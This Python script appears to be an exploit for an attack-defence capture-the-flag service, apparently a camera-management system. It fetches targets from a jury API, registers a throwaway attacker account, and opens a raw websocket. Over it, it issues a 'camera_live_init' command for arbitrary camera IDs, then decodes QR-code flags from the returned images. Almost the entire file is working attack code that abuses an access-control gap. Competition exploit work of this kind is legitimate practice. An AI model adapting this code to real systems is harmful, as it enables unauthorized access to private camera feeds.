import base64
import json
import os
import secrets
import socket
import struct
import urllib.parse

import cv2
import numpy as np
import requests

JURY_IP = os.environ.get("JURY_IP", "10.10.10.10")
SERVICE_NAME = os.environ.get("SERVICE_NAME", "guzno")
PORT = int(os.environ.get("SKUDIK_PORT", "8081"))


def _parse_entries(items):
    entries = []
    for item in items:
        if isinstance(item, str):
            try:
                parsed = json.loads(item)
            except json.JSONDecodeError:
                continue
            if isinstance(parsed, dict):
                entries.append(parsed)
        elif isinstance(item, dict):
            entries.append(item)
    return entries


def get_attack_data(target: str):
    response = requests.get(f"http://{JURY_IP}/api/client/attack_data", timeout=10)
    response.raise_for_status()
    data = response.json()
    if SERVICE_NAME not in data:
        raise RuntimeError(f"service {SERVICE_NAME!r} is absent from attack data")
    return _parse_entries(data[SERVICE_NAME].get(target, []))


def decode_qr(image_bytes: bytes) -> str:
    image = cv2.imdecode(np.frombuffer(image_bytes, np.uint8), cv2.IMREAD_COLOR)
    if image is None:
        return ""
    detector = cv2.QRCodeDetector()
    text, _, _ = detector.detectAndDecode(image)
    if text:
        return text
    enlarged = cv2.resize(image, None, fx=2, fy=2, interpolation=cv2.INTER_NEAREST)
    text, _, _ = detector.detectAndDecode(enlarged)
    return text or ""


def attacker_session(base: str) -> str:
    login = "atk" + secrets.token_hex(6)
    password = secrets.token_hex(12)
    response = requests.post(
        f"{base}/api/system/register",
        json={"login": login, "password": password, "displayName": "Attacker"},
        timeout=10,
    )
    response.raise_for_status()
    response = requests.post(
        f"{base}/api/system/auth",
        json={"authType": "password", "login": login, "password": password},
        timeout=10,
    )
    response.raise_for_status()
    return response.json()["token"]


def websocket_camera_image(
    host: str, token: str, camera_id: int, port: int = PORT, timeout: int = 10
) -> bytes:
    sock = socket.create_connection((host, port), timeout=timeout)
    sock.settimeout(timeout)
    buffer = bytearray()

    def read_exact(size: int) -> bytes:
        while len(buffer) < size:
            chunk = sock.recv(max(4096, size - len(buffer)))
            if not chunk:
                raise RuntimeError("websocket connection closed")
            buffer.extend(chunk)
        data = bytes(buffer[:size])
        del buffer[:size]
        return data

    def send_frame(opcode: int, payload: bytes) -> None:
        mask = os.urandom(4)
        if len(payload) < 126:
            header = struct.pack("!BB", 0x80 | opcode, 0x80 | len(payload))
        elif len(payload) <= 0xFFFF:
            header = struct.pack("!BBH", 0x80 | opcode, 0x80 | 126, len(payload))
        else:
            header = struct.pack("!BBQ", 0x80 | opcode, 0x80 | 127, len(payload))
        masked = bytes(byte ^ mask[index % 4] for index, byte in enumerate(payload))
        sock.sendall(header + mask + masked)

    def send_json(payload) -> None:
        send_frame(0x1, json.dumps(payload, separators=(",", ":")).encode())

    def receive_json():
        while True:
            first, second = read_exact(2)
            opcode = first & 0x0F
            length = second & 0x7F
            if length == 126:
                length = struct.unpack("!H", read_exact(2))[0]
            elif length == 127:
                length = struct.unpack("!Q", read_exact(8))[0]
            if second & 0x80:
                mask = read_exact(4)
                payload = read_exact(length)
                payload = bytes(
                    byte ^ mask[index % 4] for index, byte in enumerate(payload)
                )
            else:
                payload = read_exact(length)
            if opcode == 0x8:
                raise RuntimeError("websocket server closed the connection")
            if opcode == 0x9:
                send_frame(0xA, payload)
                continue
            if opcode != 0x1:
                continue
            try:
                return json.loads(payload)
            except ValueError as error:
                raise RuntimeError("websocket returned invalid JSON") from error

    try:
        key = base64.b64encode(os.urandom(16)).decode()
        query = urllib.parse.quote(token, safe="")
        sock.sendall(
            (
                f"GET /api/ws?token={query} HTTP/1.1\r\n"
                f"Host: {host}:{port}\r\n"
                "Upgrade: websocket\r\n"
                "Connection: Upgrade\r\n"
                f"Sec-WebSocket-Key: {key}\r\n"
                "Sec-WebSocket-Version: 13\r\n\r\n"
            ).encode()
        )
        while b"\r\n\r\n" not in buffer:
            chunk = sock.recv(4096)
            if not chunk:
                raise RuntimeError("websocket handshake closed")
            buffer.extend(chunk)
        header, remainder = bytes(buffer).split(b"\r\n\r\n", 1)
        buffer.clear()
        buffer.extend(remainder)
        if b" 101 " not in header.split(b"\r\n", 1)[0]:
            raise RuntimeError(
                "websocket upgrade failed: "
                + header.split(b"\r\n", 1)[0].decode(errors="replace")
            )

        greeting = receive_json()
        if not isinstance(greeting, dict) or not greeting.get("uid"):
            raise RuntimeError("websocket greeting is malformed")
        send_json({"subscribe": "ws_sysserver"})
        while True:
            message = receive_json()
            if (
                isinstance(message, dict)
                and message.get("from") == "ws_sysserver"
                and message.get("subscribe") == "success"
            ):
                break
            body = message.get("message") if isinstance(message, dict) else None
            if isinstance(body, dict) and body.get("status") == "camera_message":
                raise RuntimeError(body.get("message") or "camera error")

        send_json(
            {
                "to": "ws_sysserver",
                "message": {
                    "Cmd": "camera_live_init",
                    "DeviceID": camera_id,
                    "TemplateID": 1,
                    "PointID": "sploit",
                    "isStream": False,
                },
            }
        )
        while True:
            message = receive_json()
            body = message.get("message") if isinstance(message, dict) else None
            if isinstance(body, dict) and body.get("status") == "camera_message":
                raise RuntimeError(body.get("message") or "camera error")
            if isinstance(body, dict) and body.get("status") == "camera_image":
                encoded = body.get("image")
                if not encoded:
                    raise RuntimeError("camera_image has no image payload")
                return base64.b64decode(encoded)
    finally:
        sock.close()
